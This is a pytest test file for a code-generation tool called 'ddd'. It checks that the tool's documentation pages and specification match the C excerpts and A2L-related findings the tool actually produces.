    @pytest.mark.parametrize(("kind", "model", "key"), WHOLE_NUMBER_KEYS)
    def test_a_strict_integer_key_says_it_is_written_without_a_point(
        self, kind: str, model: str, key: str
    ) -> None:
        described = published(kind)["$defs"][model]["properties"][key]["description"]
        assert "without a decimal point" in described, described

    @pytest.mark.parametrize(("kind", "model", "key", "phrase"), REFUSED_BUT_NOT_BY_A_CONSTRAINT)
    def test_a_key_the_loader_polices_says_what_it_refuses(
        self, kind: str, model: str, key: str, phrase: str
    ) -> None:
        described = published(kind)["$defs"][model]["properties"][key]["description"]
        assert phrase in described, described


class TestToolbox:
    """The findings of ddd tool from-elf, held to the one table of them: each is named in the
    user guide and in the specification, as every check of the catalogue is."""

    GUIDE = PAGES["docs/toolbox.rst"]

    @pytest.mark.parametrize("finding", sorted(FINDINGS))
    def test_every_finding_of_the_tool_is_named_in_the_guide(self, finding: str) -> None:
        assert f"``{finding}``" in self.GUIDE

    @pytest.mark.parametrize("finding", sorted(FINDINGS))
    def test_every_finding_of_the_tool_is_named_in_the_spec(self, finding: str) -> None:
        assert f"`{finding}`" in SPEC

    @pytest.mark.parametrize(("finding", "severity"), sorted(FINDINGS.items()))
    def test_the_guide_gives_every_finding_the_severity_the_tool_reports_it_with(
        self, finding: str, severity: str
    ) -> None:
        """A finding's severity decides the exit status; the guide is where a user reads it."""
        assert f"   * - ``{finding}``\n     - {severity}\n" in self.GUIDE

    def test_both_pages_state_that_only_a_full_width_constant_of_a_signed_enum_is_negative(
        self,
    ) -> None:
        """The reader sign-extends an enumerator only for a signed enum, from a constant as
        wide as the enum; an unsigned enum's 200, or a signed one's, is the value it holds."""
        spec = " ".join(SPEC.split())
        guide = " ".join(self.GUIDE.split())
        assert (
            "Only an enumerator of a signed enum, written as a fixed-width constant as wide as "
            "the enum, with its top bit set, is negative" in spec
        )
        assert (
            "An enumerator of a signed enum is negative only where its fixed-width constant is "
            "as wide as the enum and its top bit is set" in guide
        )
        for text in (spec, guide):
            assert "whether its form is narrower or wider than the enum" in text


class TestWhatIsDetectedAndWhatIsNot:
    """A shared type and a restated definition trade detection against one edit, and the pages
    say so in one voice: the check compares descriptions, never a description with code."""

    CONCEPT = flattened(PAGES["docs/concept.rst"])
    FAQ = flattened(PAGES["docs/faq.rst"])
    TYPES = flattened(PAGES["docs/file_formats/types.rst"])
    TEMPLATES = flattened(PAGES["docs/templates.rst"])
    SPEC_TEXT = flattened(SPEC)
    EDITOR = flattened(EDITOR_INTEGRATION)

    def test_the_concept_page_says_the_check_compares_descriptions_and_never_code(self) -> None:
        assert (
            "``ddd check`` compares **descriptions**. It never compares a description with code"
            in self.CONCEPT
        )

    def test_the_concept_page_says_a_rescaled_type_is_one_edit_no_reader_shows(self) -> None:
        assert "The rescale is one edit that no reader's description shows" in self.CONCEPT
        assert "``ddd compare`` against a baseline dump archived before the change" in self.CONCEPT

    def test_the_concept_page_says_the_restated_definition_is_what_the_check_sees(self) -> None:
        assert (
            "This redundancy is what lets ``ddd check`` see the two sides drift apart. It does "
            "not reach the code" in self.CONCEPT
        )

    def test_the_concept_page_says_reconciling_leaves_the_code_alone(self) -> None:
        assert (
            "The descriptions agree afterwards, and the code that reads the variable is "
            "untouched" in self.CONCEPT
        )

    def test_the_concept_page_no_longer_says_a_shared_declaration_could_never_notice(self) -> None:
        assert "which a single shared declaration could never do" not in self.CONCEPT
        assert "which a shared type, naming the meaning once, trades away" in self.CONCEPT

    def test_one_edit_in_one_file_is_said_of_a_shared_type_only(self) -> None:
        assert (
            "Changing the scaling is one edit in one file when the variables name a shared type"
            in self.CONCEPT
        )
        assert "one edit in each declaring file when each restates its definition" in self.CONCEPT

    def test_the_faq_says_what_a_shared_type_costs(self) -> None:
        assert (
            "there is nothing left for them to disagree about, which is also what it costs: "
            "``ddd check`` cannot see two descriptions drift apart when there is one" in self.FAQ
        )

    def test_the_types_page_says_the_check_is_given_up(self) -> None:
        assert "It is also a check given up" in self.TYPES

    def test_the_quick_fix_pages_say_the_readers_code_is_not_touched(self) -> None:
        assert "the code of the components that read the variable is not touched" in self.EDITOR
        assert "never the code of the components that read the variable" in self.SPEC_TEXT

    def test_the_spec_and_the_templates_page_say_what_the_example_header_writes(self) -> None:
        assert "a rescale changes the header every reader includes" in self.SPEC_TEXT
        assert "#define Speed__FACTOR (0.1)" in self.TEMPLATES
        assert "#define Speed__OFFSET (-40.0)" in self.TEMPLATES
        assert "The example writes nothing for any other kind of conversion" in self.TEMPLATES


class TestTheSmallSentencesOfTheTemplateAndArtefactsPages:
    """What the pages say of the literals, the sections, the include guard, the linear
    conversion and the compu method names, each held to the code that does it."""

    TEMPLATES = flattened(PAGES["docs/templates.rst"])
    ARTEFACTS = flattened(PAGES["docs/generated_artefacts.rst"])
    DICTIONARY = flattened(PAGES["docs/data_dictionary.rst"])
    SPEC_TEXT = flattened(SPEC)

    @pytest.mark.parametrize(
        "value",
        [
            -2147483648,
            2147483647,
            2147483648,
            4294967295,
            -2147483649,
            -9223372036854775808,
            18446744073709551615,
        ],
    )
    def test_the_templates_page_names_the_literal_each_value_renders_as(self, value: int) -> None:
        from ddd.backends.c.literals import c_constant_literal

        assert f"``{c_constant_literal(value)}``" in self.TEMPLATES

    def test_the_templates_page_says_the_literal_depends_on_the_range_alone(self) -> None:
        assert "depends on the value's range alone" in self.TEMPLATES
        assert "although an ``unsigned int`` holds it" in self.TEMPLATES
        assert "is the unary minus applied to ``2147483648``" in self.TEMPLATES

    def test_the_templates_page_no_longer_calls_the_literal_the_narrowest_type(self) -> None:
        assert "The two differ only at the ends" not in self.TEMPLATES
        assert "narrowest type that holds it" not in self.TEMPLATES

    def test_the_templates_page_says_an_object_states_the_enum_the_types_header_declares(
        self,
    ) -> None:
        assert (
            "the enum's entries in ``model.enums``, so an object whose own copy documents less "
            "states the copy the types header declares"
        ) in self.TEMPLATES

    def test_the_templates_page_says_a_placed_object_is_in_both_lists(self) -> None:
        assert "A placed object is in its component's group as well" in self.TEMPLATES
        assert "defines it twice" in self.TEMPLATES
        assert "Objects without a ``section`` are not here" not in self.TEMPLATES

    def test_the_templates_page_says_an_underscore_at_the_edge_of_a_name_stays_in_the_guard(
        self,
    ) -> None:
        from ddd.backends.c.literals import component_guard, guard_name

        for name in ("Valve_", "_valve", "_valve_"):
            assert f"``{component_guard(name)}``" in self.TEMPLATES
        assert "No guard holds a double underscore" in self.TEMPLATES
        assert "``DDD_COMPONENT_VALVE__H``" not in self.TEMPLATES
        assert guard_name("a-", "b") == "A_B_H"
        assert "the underscores at either end are dropped" in self.TEMPLATES
        assert "is kept, the ones at its edges" not in self.TEMPLATES

    def test_a_double_underscore_is_said_to_be_reserved_by_cplusplus(self) -> None:
        """C reserves a name that begins with two underscores, or with one and a capital, and
        C++ one that holds two anywhere, which is what a guard and the scale macros meet."""
        from ddd.backends.c.literals import component_guard

        said = "No guard holds a double underscore, which C++ reserves wherever it stands"
        assert said in self.TEMPLATES
        assert "which c reserves" not in self.TEMPLATES
        assert "which C++ reserves wherever it stands" in flattened(component_guard.__doc__ or "")
        assert "which c reserves" not in (component_guard.__doc__ or "")
        assert (
            "The names are sound C, which reserves a name that begins with two underscores, or "
            "with one and a capital letter, but not one that holds two further in. C++ reserves "
            "that too, so a C++ unit including the header meets ``Speed__FACTOR`` as a name "
            "reserved to the implementation"
        ) in self.TEMPLATES
        assert "renames the macros in the two lines of the ``scale`` macro" in self.TEMPLATES

    @pytest.mark.parametrize("text", ["SPEC_TEXT", "ARTEFACTS"])
    def test_the_linear_conversion_is_said_to_be_a_choice_against_the_standard(
        self, text: str
    ) -> None:
        page = getattr(self, text)
        assert "``LINEAR``" in page.replace("`LINEAR`", "``LINEAR``")
        assert "``RAT_FUNC``" in page.replace("`RAT_FUNC`", "``RAT_FUNC``")
        assert "ASAP2 1.6.1" in page
        assert "is not an option of the tool" in page
        assert "states a linear function exactly" not in page
        assert "keeps the type of its methods" in page
        assert "a choice" in page

    @pytest.mark.parametrize("text", ["SPEC_TEXT", "ARTEFACTS"])
    def test_the_unsuffixed_name_is_said_to_go_to_the_first_record_of_the_file(
        self, text: str
    ) -> None:
        page = getattr(self, text)
        assert "whose record the file writes first" in page
        assert "then the other calibration objects, curves and maps among them" in page
        assert "before the member paths" not in page

    def test_the_dictionary_page_names_no_keyword_the_format_lacks(self) -> None:
        assert "LOWER_LIMIT" not in self.DICTIONARY
        assert "UPPER_LIMIT" not in self.DICTIONARY
        assert "read from one field" not in self.DICTIONARY
        assert "``MATRIX_DIM`` from ``shape``" in self.DICTIONARY
        assert "writes the array from ``dimensions``" in self.DICTIONARY


class TestWhatThePagesSayOfTheFieldASizeIsNamedBy:
    """A size past 65,535 is named by the field its record writes. A string measurement stays
    the byte array it is, with a ``MATRIX_DIM``; only a string characteristic has a
    ``NUMBER``; and a string member, named once at its type, reaches both."""

    @pytest.mark.parametrize(
        ("text", "tick"),
        [(flattened(SPEC), "`"), (flattened(CONSISTENCY_CHECKS), "``")],
        ids=["SPEC", "the check reference"],
    )
    def test_spec_and_the_check_reference_name_the_records_field(
        self, text: str, tick: str
    ) -> None:
        assert (
            f"the {tick}MATRIX_DIM{tick} of an array, a string measurement's among them, the "
            f"{tick}NUMBER{tick} of a string characteristic"
        ) in text
        assert "the finding names the field the record writes" in text
        assert "a string member naming both of its fields" in text
        assert f"the {tick}NUMBER{tick} of a string and" not in text


C_BLOCK = re.compile(r"^(?:\.\. code-block:: c|```c)$")
CAPTION = re.compile(r"^/\* ([\w./]+?\.[ch])\b[^*]*\*/$")
"""A comment opening an excerpt that names the file it is of: ``/* ddd_globals.c */``, or
``/* Controller.h, shortened - ... */``. A generated file opens with a banner of its own, whose
first line is ``/*`` alone, so no generated line reads as one."""


def c_blocks(page: str) -> list[list[str]]:
    """Every block of c a page shows, dedented, without the blank lines at its ends."""
    lines = PAGES[page].splitlines()
    found: list[list[str]] = []
    for number, text in enumerate(lines):
        if not C_BLOCK.match(text.strip()):
            continue
        body: list[str] = []
        for line in lines[number + 1 :]:
            if text.startswith("```"):
                if line.startswith("```"):
                    break
                body.append(line)
            elif line.strip() and not line.startswith("   "):
                break
            else:
                body.append(line[3:])
        while body and not body[0].strip():
            body.pop(0)
        while body and not body[-1].strip():
            body.pop()
        found.append([line.rstrip() for line in body])
    return found


def without_version(line: str) -> str:
    """A banner names the version that wrote the file, which a page shows as it was then."""
    return re.sub(r"\bddd \d+\.\d+\.\d+\b", "ddd VERSION", line)


class Excerpt(NamedTuple):
    """One block of c a page shows as the example templates' output, and the run it is held to.

    ``opening`` is the block's first lines, which tell it from the page's other blocks. ``file``
    is the file of the run it is from, or nothing where the block's own caption comments name
    it. ``held`` is how much of the file it shows: ``whole``, a ``slice`` of consecutive lines,
    or ``shortened``, its lines in the file's order with some left out - a declaration never
    without the scale macros that follow it.
    """

    page: str
    opening: tuple[str, ...]
    project: str
    file: str | None
    held: Literal["whole", "slice", "shortened"]


GETTING_STARTED = "docs/getting_started.rst"
ARTEFACTS_PAGE = "docs/generated_artefacts.rst"
VARIABLES_PAGE = "docs/file_formats/variable_definition.rst"
RULE = "/* " + "-" * 75

EXCERPTS: tuple[Excerpt, ...] = (
    Excerpt(GETTING_STARTED, ("/*", " * ddd_globals.c"), "thermostat", "ddd_globals.c", "whole"),
    Excerpt(GETTING_STARTED, ("/*", " * SensorHub.h"), "thermostat", "SensorHub.h", "whole"),
    Excerpt(GETTING_STARTED, ("/*", " * Controller.h"), "thermostat", "Controller.h", "whole"),
    Excerpt(ARTEFACTS_PAGE, ("/*", " * ddd_types.h"), "demo", "ddd_types.h", "whole"),
    Excerpt(
        ARTEFACTS_PAGE,
        (RULE, " * Controller - Consumes the raw values and produces the derived ones"),
        "demo",
        "ddd_globals.c",
        "slice",
    ),
    Excerpt(
        ARTEFACTS_PAGE,
        ("/*", " * Interface of software component 'UserInterface'."),
        "demo",
        "UserInterface.h",
        "slice",
    ),
    Excerpt(ARTEFACTS_PAGE, ("#if defined(FEATURE_X)",), "demo", "ddd_globals.c", "slice"),
    Excerpt(ARTEFACTS_PAGE, ("/*", " * ddd_globals.c"), "demo", "ddd_globals.c", "slice"),
    Excerpt(
        "docs/concept.rst",
        ("/* Controller.h, shortened - the whole file has the same three sections */",),
        "demo",
        None,
        "shortened",
    ),
    Excerpt(
        "docs/file_formats/component.rst",
        ("/* outputs - written by Controller, read by other components */",),
        "demo",
        "Controller.h",
        "shortened",
    ),
    Excerpt(
        "docs/file_formats/component.rst",
        ("#if defined(FEATURE_X)",),
        "demo",
        "ddd_globals.c",
        "slice",
    ),
    Excerpt(
        "docs/faq.rst",
        ("/* ddd_globals.c */", "DDD_RETAIN uint16_t ValueD[8];"),
        "demo",
        None,
        "slice",
    ),
    Excerpt(
        "docs/faq.rst",
        ("/* ddd_globals.c */", "DDD_RETAIN int16_t InletTemperature = -400;"),
        "storage",
        None,
        "slice",
    ),
    Excerpt("docs/file_formats/constants.rst", ("/* ddd_types.h */",), "vocabulary", None, "slice"),
    Excerpt(
        "docs/file_formats/conversions.rst", ("/* Level_t */",), "enums", "ddd_types.h", "slice"
    ),
    Excerpt(
        "docs/file_formats/conversions.rst",
        ("/** Software label of the controller, as text (calibration value block) */",),
        "demo",
        "ddd_globals.c",
        "slice",
    ),
    Excerpt(
        "docs/file_formats/sections.rst",
        ('DDD_RETAIN volatile uint16_t Speed __attribute__((section(".fast_ram")));',),
        "sections",
        "ddd_globals.c",
        "shortened",
    ),
    Excerpt(
        "docs/file_formats/types.rst",
        ("#include <stdint.h>",),
        "structures",
        "ddd_types.h",
        "slice",
    ),
    Excerpt(
        "docs/file_formats/types.rst",
        ("/* Sample_t - One reading and the instant it was taken */",),
        "structures",
        "ddd_types.h",
        "shortened",
    ),
    Excerpt(
        "docs/file_formats/types.rst",
        ("/** The inlet sensor as this ecu sees it */",),
        "structures",
        "ddd_globals.c",
        "shortened",
    ),
    *(
        Excerpt(VARIABLES_PAGE, opening, "demo", "ddd_globals.c", "slice")
        for opening in (
            ("/** Floating point measurement without a conversion [degC] */",),
            (
                "/** Second calibratable curve over the same shared axis [%] (calibration curve "
                "over AxisA) */",
            ),
            ("/** Array measurement with four elements [V] */",),
            (
                "/** Single calibratable constant [Hz] (calibration parameter) */",
                "DDD_RETAIN const uint16_t ParameterA = 3200U;",
            ),
            ("/** Calibratable array of constants (calibration value block) */",),
            ("/** Shared axis indexed by ValueE [Hz] (calibration axis, 6 points) */",),
            ("/** Calibratable curve over AxisA [ms] (calibration curve over AxisA) */",),
            (
                "/** Calibratable map over AxisA and AxisB [%] (calibration map over AxisA and "
                "AxisB) */",
            ),
        )
    ),
)
"""Every block of c a page shows as what the example templates write, with the run it is of.

The demo, ``examples/structures`` and ``examples/vocabulary`` are shipped; the thermostat is
the tutorial's own, written from its page as its reader writes it. Three are projects a page
describes without shipping, built below as the page tells them: ``storage``, the two sensors
of the FAQ's ``storage-mismatch``; ``sections``, the sections page's ``Speed`` and a ``Gain``;
and ``enums``, the two spellings of an enum the conversions page shows."""

ILLUSTRATIONS: tuple[tuple[str, tuple[str, ...]], ...] = (
    # A flat table's declaration, its initialiser elided.
    (
        "docs/data_dictionary.rst",
        ("DDD_RETAIN const uint32_t M[2 + (16) * (16)] = { 16U, 16U, ... };",),
    ),
    # One line of each of two images' headers, of projects the page describes.
    ("docs/faq.rst", ("/* build/full/Controller.h */",)),
    # The better documented of two copies of an enum, the components left to the reader.
    ("docs/file_formats/conversions.rst", ("typedef enum",)),
    # The demo's ParameterA as it would be with "volatile": true.
    (
        VARIABLES_PAGE,
        (
            "/** Single calibratable constant [Hz] (calibration parameter) */",
            "DDD_RETAIN const volatile uint16_t ParameterA = 3200U;",
        ),
    ),
    # The four ways the two qualifiers compose, each labelled.
    (
        ARTEFACTS_PAGE,
        ('volatile uint16_t Speed;            /* measurement, "volatile": true  */',),
    ),
    # A declaration of c, for the order of its indices.
    (ARTEFACTS_PAGE, ("uint8_t Table[2][3];",)),
)
"""The blocks of c a page shows that are not a run's output, each with why."""


def interface(name: str, *entries: tuple[str, dict[str, Any]]) -> dict[str, Any]:
    """A component description, each entry a scope and a definition."""
    return {
        "component": {
            "name": name,
            "interface": [{"scope": scope, "definition": entry} for scope, entry in entries],
        }
    }


INLET_TEMPERATURE: dict[str, Any] = {
    "name": "InletTemperature",
    "kind": "measurement",
    "datatype": "sint16",
    "unit": "degC",
    "conversion": {"factor": 0.1},
    "volatile": False,
}

STORAGE_PROJECT: dict[str, Any] = {
    "device.ddd.json": {
        "project": {"name": "Device", "includes": ["sensor_hub.ddd.json", "controller.ddd.json"]}
    },
    "sensor_hub.ddd.json": interface(
        "SensorHub",
        ("output", {**INLET_TEMPERATURE, "init": -400, "a2l": {"format": "%5.1"}}),
    ),
    "controller.ddd.json": interface(
        "Controller", ("input", {**INLET_TEMPERATURE, "a2l": {"format": "%8.3"}})
    ),
}
"""The FAQ's two sensors: one variable whose two declarations disagree about its a2l format."""

SECTIONS_PROJECT: dict[str, Any] = {
    "p.ddd.json": {"project": {"name": "P", "includes": ["s.ddd.json", "a.ddd.json"]}},
    "s.ddd.json": {
        "sections": [
            {"section": ".fast_ram", "access": "read-write", "alignment": 4},
            {"section": ".calib", "access": "read-only", "alignment": 4},
        ]
    },
    "a.ddd.json": interface(
        "A",
        (
            "output",
            {
                "name": "Speed",
                "kind": "measurement",
                "datatype": "uint16",
                "conversion": {},
                "volatile": True,
                "section": ".fast_ram",
            },
        ),
        (
            "local",
            {
                "name": "Gain",
                "kind": "parameter",
                "datatype": "uint32",
                "conversion": {},
                "init": 3,
                "volatile": False,
                "section": ".calib",
            },
        ),
    ),
}
"""The sections page's ``Speed`` as its block shows it, and a ``Gain`` in ``.calib``."""


def level(name: str, value: int, description: str) -> dict[str, Any]:
    return {"name": name, "value": value, "description": description}


ENUMS_PROJECT: dict[str, Any] = {
    "p.ddd.json": {"project": {"name": "P", "includes": ["a.ddd.json"]}},
    "a.ddd.json": interface(
        "A",
        (
            "local",
            {
                "name": "Mode",
                "kind": "measurement",
                "description": "Short form",
                "datatype": "uint8",
                "conversion": {
                    "kind": "enum",
                    "name": "Mode_t",
                    "enumerators": {"MODE_OFF": 0, "MODE_RUN": 1, "MODE_FAULT": 15},
                },
                "volatile": False,
            },
        ),
        (
            "local",
            {
                "name": "Level",
                "kind": "measurement",
                "description": "Long form",
                "datatype": "uint8",
                "conversion": {
                    "name": "Level_t",
                    "enumerators": [
                        level("LEVEL_LOW", 0, "below the working range"),
                        level("LEVEL_OK", 1, "inside the working range"),
                        level("LEVEL_HIGH", 2, "above the working range"),
                    ],
                },
                "volatile": False,
            },
        ),
    ),
}
"""The conversions page's two spellings of an enum, as its blocks show them."""


@pytest.fixture(scope="module")
def runs(tmp_path_factory: pytest.TempPathFactory) -> dict[str, dict[str, list[str]]]:
    """The c the example templates write for every project an excerpt is of, once per run of
    this module, each file as its lines, the version in its banner left out."""
    from conftest import TEMPLATES, write_tree
    from test_transcripts import written_files

    root = tmp_path_factory.mktemp("generated-c")
    tutorial = written_files(ROOT / GETTING_STARTED)
    projects = {
        "demo": DEMO,
        "structures": ROOT / "examples" / "structures" / "project.ddd.json",
        "vocabulary": ROOT / "examples" / "vocabulary" / "project.ddd.json",
        "thermostat": write_tree(root / "thermostat", tutorial) / "thermostat.ddd.json",
        "storage": write_tree(root / "storage", STORAGE_PROJECT) / "device.ddd.json",
        "sections": write_tree(root / "sections", SECTIONS_PROJECT) / "p.ddd.json",
        "enums": write_tree(root / "enums", ENUMS_PROJECT) / "p.ddd.json",
    }
    found: dict[str, dict[str, list[str]]] = {}
    for name, project in projects.items():
        output = root / name / "gen"
        printed = io.StringIO()
        with contextlib.redirect_stderr(printed), contextlib.redirect_stdout(printed):
            arguments = ["generate", "c", str(project), "-o", str(output), "-t", str(TEMPLATES)]
            status = main(arguments)
        assert status == EXIT_OK, printed.getvalue()
        found[name] = {
            path.name: path.read_text(encoding="utf-8")
            .replace(f"ddd {__version__}", "ddd VERSION")
            .splitlines()
            for path in sorted(output.iterdir())
            if path.suffix in (".c", ".h")
        }
    return found


class TestTheGeneratedCThePagesShow:
    """Every excerpt of generated c a page shows is held to a run of the project it is from.

    Three kinds of line drifted while no test read them: the ``DDD_RETAIN`` the example
    definition template writes before each definition, the scale macros its component header
    writes after a linear input or output, and the comment the definition file opens with. A
    page holding the file whole holds every line of it; a slice holds consecutive lines; a
    shortened excerpt holds lines in the file's order, and a declaration it shows is followed
    by the macros that follow it in the file.
    """

    @staticmethod
    def parts(excerpt: Excerpt, block: list[str]) -> list[tuple[str, list[str]]]:
        """The block cut at the captions naming a file, each part with the file it is of."""
        parts: list[tuple[str | None, list[str]]] = [(excerpt.file, [])]
        for line in block:
            caption = CAPTION.match(line)
            if caption:
                parts.append((caption.group(1), []))
            else:
                parts[-1][1].append(without_version(line))
        found: list[tuple[str, list[str]]] = []
        for file, lines in parts:
            while lines and not lines[-1]:
                lines.pop()
            if lines:
                assert file is not None, f"{excerpt.page}: {excerpt.opening[0]!r} names no file"
                found.append((file, lines))
        return found

    @staticmethod
    def problem(held: str, shown: list[str], file: list[str]) -> str | None:
        """What is wrong with ``shown`` as an excerpt of ``file``, or nothing."""
        if held == "whole":
            return None if shown == file else "is not the whole file"
        if held == "slice":
            width = len(shown)
            if any(file[at : at + width] == shown for at in range(len(file) - width + 1)):
                return None
            return "is no run of lines of it"
        position = 0
        for index, line in enumerate(shown):
            try:
                position = file.index(line, position) + 1
            except ValueError:
                return f"has {line!r}, which the file has not got there"
            if line.startswith("extern "):
                after = file[position:]
                macros = list(itertools.takewhile(lambda text: text.startswith("#define "), after))
                if shown[index + 1 : index + 1 + len(macros)] != macros:
                    return f"shows {line!r} without the macros after it: {macros}"
        return None

    @staticmethod
    def opens(block: list[str], opening: tuple[str, ...]) -> bool:
        return tuple(block[: len(opening)]) == opening

    def located(self, excerpt: Excerpt) -> list[str]:
        blocks = [block for block in c_blocks(excerpt.page) if self.opens(block, excerpt.opening)]
        assert len(blocks) == 1, f"{excerpt.page}: {len(blocks)} blocks of c open {excerpt.opening}"
        return blocks[0]

    @pytest.mark.parametrize(
        "excerpt", EXCERPTS, ids=lambda excerpt: f"{excerpt.page}: {excerpt.opening[-1][:40]}"
    )
    def test_each_excerpt_is_what_the_run_writes(
        self, excerpt: Excerpt, runs: dict[str, dict[str, list[str]]]
    ) -> None:
        for file, shown in self.parts(excerpt, self.located(excerpt)):
            written = runs[excerpt.project][file]
            problem = self.problem(excerpt.held, shown, written)
            assert problem is None, (
                f"{excerpt.page}: the excerpt of {file} {problem}; the run of {excerpt.project} "
                f"writes:\n" + "\n".join(written)
            )

    def test_every_block_of_c_on_a_page_is_held_or_said_to_be_an_illustration(self) -> None:
        """A new excerpt has to join one list or the other, so that none is shown unread."""
        claimed = [(excerpt.page, excerpt.opening) for excerpt in EXCERPTS] + list(ILLUSTRATIONS)
        loose = [
            (page, block[0])
            for page in PAGES
            for block in c_blocks(page)
            if sum(page == owner and self.opens(block, opening) for owner, opening in claimed) != 1
        ]
        assert not loose, f"blocks of c held by no excerpt and called no illustration: {loose}"


class TestEveryShownRunThatDefaultsTheByteOrderSaysSo:
    """A run that writes an a2l with neither ``--byte-order`` nor an image prints the info
    ``byte-order-defaulted`` and counts it, so a page showing one shows that too. The runs a
    page shows and the documentation tests do not re-run are held here, since nothing else
    reads them: seven of them had kept the output of the runs before the info."""

    COUNT = re.compile(r"^\d+ (?:errors?|warnings?|infos?)(?:, \d+ (?:errors?|warnings?|infos?))*$")

    @staticmethod
    def defaulting() -> list[Any]:
        from test_transcripts import PAGES as TRANSCRIBED
        from test_transcripts import transcripts

        found = []
        for page in TRANSCRIBED:
            for transcript in transcripts(page):
                words = transcript.command.split()
                if words[:2] != ["ddd", "generate"] or words[2] not in ("all", "a2l"):
                    continue
                if any(option in words for option in ("--byte-order", "--image", "--without")):
                    continue
                if (
                    not transcript.shown
                    or transcript.shown[0].strip() == "..."
                    or (transcript.shown[0].startswith("ddd: "))
                ):
                    continue  # a page leaving the findings out, or a usage error, which has none
                found.append(transcript)
        return found

    def test_the_runs_are_found(self) -> None:
        assert len(self.defaulting()) >= 15

    def test_each_shows_the_info_and_counts_it(self) -> None:
        wrong = []
        for transcript in self.defaulting():
            counts = [line for line in transcript.shown if self.COUNT.match(line.strip())]
            says = any("info[byte-order-defaulted]" in line for line in transcript.shown)
            if not (says and counts and re.search(r"\d+ infos?$", counts[0].strip())):
                wrong.append(f"{transcript.where}: $ {transcript.command}")
        assert not wrong, "runs shown without byte-order-defaulted or its count:\n" + "\n".join(
            wrong
        )


class TestWhatTheA2lChecksCannotSee:
    """``a2l-keyword`` and ``a2l-unrepresentable`` are judged from the descriptions alone: they
    skip what the a2l keeps out and hold what the closure over references brings in, and since
    neither check reads the image or the map, an object a run drops because its build holds
    none of it is held too."""

    SPEC_TEXT = flattened(SPEC)
    CHECKS_TEXT = flattened(CONSISTENCY_CHECKS)
    RELEASE = flattened(CHANGELOG.split("\n## ", 2)[1])

    @staticmethod
    def a2l(tick: str) -> str:
        return "A2L" if tick == "`" else "a2l"

    @pytest.mark.parametrize(
        ("text", "tick"), [("SPEC_TEXT", "`"), ("CHECKS_TEXT", "``")], ids=["SPEC", "checks"]
    )
    def test_the_keyword_check_skips_what_the_a2l_keeps_out_and_holds_what_the_closure_brings_in(
        self, text: str, tick: str
    ) -> None:
        page = getattr(self, text)
        a2l = self.a2l(tick)
        who, member = (
            ("an object or a member that states", "")
            if text == "SPEC_TEXT"
            else (
                "an object that states",
                "; a member that states it is always skipped, since nothing names a member from "
                "outside",
            )
        )
        assert (
            f"judged from the descriptions alone. It skips what the {a2l} keeps out and holds "
            f"what the closure over references brings in: {who} "
            f"{tick}export: false{tick} for the {a2l} is skipped, unless an exported object "
            f"names it, an axis under an exported curve or a measurement an exported axis names "
            f"as its {tick}input{tick}, and is held then{member}. It reads neither the image nor "
            f"the map, so an object a run drops because its build holds none of it "
            f"({tick}condition-left-out{tick}) still draws the error, and "
            f"{tick}-W a2l-keyword=ignore{tick} relaxes it for that run"
        ) in page
        assert f"for the {a2l} is not held, but the check reads" not in page
        assert "An object or a member the a2l leaves out is not held" not in page
        assert "member, the A2L leaves out is not held" not in page

    @pytest.mark.parametrize(
        ("text", "tick"), [("SPEC_TEXT", "`"), ("CHECKS_TEXT", "``")], ids=["SPEC", "checks"]
    )
    def test_the_limits_check_skips_what_the_a2l_keeps_out_and_holds_what_the_closure_brings_in(
        self, text: str, tick: str
    ) -> None:
        page = getattr(self, text)
        a2l = self.a2l(tick)
        assert f"fires for what the descriptions send to the {a2l}" in page
        assert (
            f"it skips what the {a2l} keeps out and holds what the closure over references "
            f"brings in, so an object kept out of the {a2l} on its own, or a member, is "
            f"skipped unless an exported object names it, an axis under an exported curve or a "
            f"measurement an exported axis names as its {tick}input{tick}"
        ) in page
        assert "is not held. Judged from the descriptions alone" not in page
        assert f"for the {a2l} is not held. Judged" not in page
        assert (
            f"neither the image nor the map, so an object a run drops because its build holds "
            f"none of it ({tick}condition-left-out{tick}) is"
        ) in page
        assert (
            f"the same, and stops a {tick}--strict{tick} run; "
            f"{tick}-W a2l-unrepresentable=ignore{tick} relaxes it for that run"
        ) in page
        assert "The check fires only for an object the A2L carries" not in page
        assert "It fires for what the file carries" not in page

    def test_the_release_note_says_it_of_both_checks(self) -> None:
        assert (
            "it skips what the a2l keeps out and holds what the closure over references brings "
            "in, so an object or a member that states `export: false` for the a2l is skipped "
            "unless an exported object names it, an axis under an exported curve or a "
            "measurement an exported axis names as its `input`; but the check cannot see"
        ) in self.RELEASE
        assert (
            "Like the keyword check, it skips what the a2l keeps out and holds what the closure "
            "over references brings in."
        ) in self.RELEASE
        assert "it holds a name only where the a2l is meant to write it" not in self.RELEASE
        assert "for the a2l is not held; but" not in self.RELEASE
        assert "so a name only such a run drops still draws the error" in self.RELEASE
        assert (
            "It cannot see a run's left-out objects either, so an object only such a run drops "
            "is still named, and `-W a2l-unrepresentable=ignore` relaxes it for that run"
        ) in self.RELEASE
        assert (
            "and so does one whose object only a run drops because its build holds none of it, "
            "since the check reads neither the image nor the map"
        ) in self.RELEASE


class TestTheRuleOfADerivedEnd:
    """The conversions page and SPEC 3.3.1 give one rule: the short decimal within four units
    in the last place, the number itself otherwise, and no end rounded outward."""

    CONVERSIONS = flattened(PAGES["docs/file_formats/conversions.rst"])
    SPEC_TEXT = flattened(SPEC)

    def test_the_conversions_page_states_the_tail_and_the_number_itself(self) -> None:
        for said in (
            "An end within four units in the last place of its twelve digit decimal is written "
            "as that decimal, ``7.65`` here, which may sit up to those four units inward of the "
            "product",
            "``sint16`` under ``factor 0.1`` gives ``3276.7`` where the product is "
            "``3276.7000000000003``",
            "Any other end is the number itself, in the fewest digits that read back as it: "
            "``uint64`` under ``factor 1`` gives ``1.8446744073709552e+19``, and ``uint32`` "
            "under 2^-10 ``4194303.9990234375``",
            "so a ``float32`` stops at ``FLT_MAX``, ``3.4028234663852886e+38``",
        ):
            assert said in self.CONVERSIONS, said
        assert "rounded to twelve significant digits" not in self.CONVERSIONS
        assert "The rounded end is what reaches" not in self.CONVERSIONS

    def test_spec_no_longer_says_an_end_is_rounded_outward(self) -> None:
        assert (
            "where it is rounded it lies within the arithmetic's tail of four units in the last "
            "place of the computed product, on whichever side of it the end falls"
        ) in self.SPEC_TEXT
        assert "it moves inward of the computed product" not in self.SPEC_TEXT
        assert "That may take the end inward of the float" not in self.SPEC_TEXT
        assert (
            "That may take the end to either side of the float, by at most four units in its "
            "last place: `7.65` is outward of the `7.6499999999999995` it replaces, and `sint16` "
            'under `{"factor": 0.1}` states `3276.7`, inward of the product `3276.7000000000003`'
        ) in self.SPEC_TEXT
